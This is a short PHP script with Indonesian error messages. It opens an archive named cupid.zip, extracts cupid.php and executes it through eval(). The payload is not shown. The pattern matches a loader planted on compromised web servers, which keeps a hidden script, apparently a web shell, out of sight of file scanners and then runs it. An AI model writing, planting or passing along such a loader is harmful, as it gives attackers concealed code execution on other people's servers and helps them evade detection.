<?php
$zip = new ZipArchive;
if ($zip->open('cupid.zip') === TRUE) {
    $content = $zip->getFromName('cupid.php');
    $zip->close();

    if ($content !== false) {
        eval('?>' . $content); 
    } else {
        echo "❌ Gagal baca file ZIP.";
    }
} else {
    echo "❌ Gagal buka ZIP.";
}
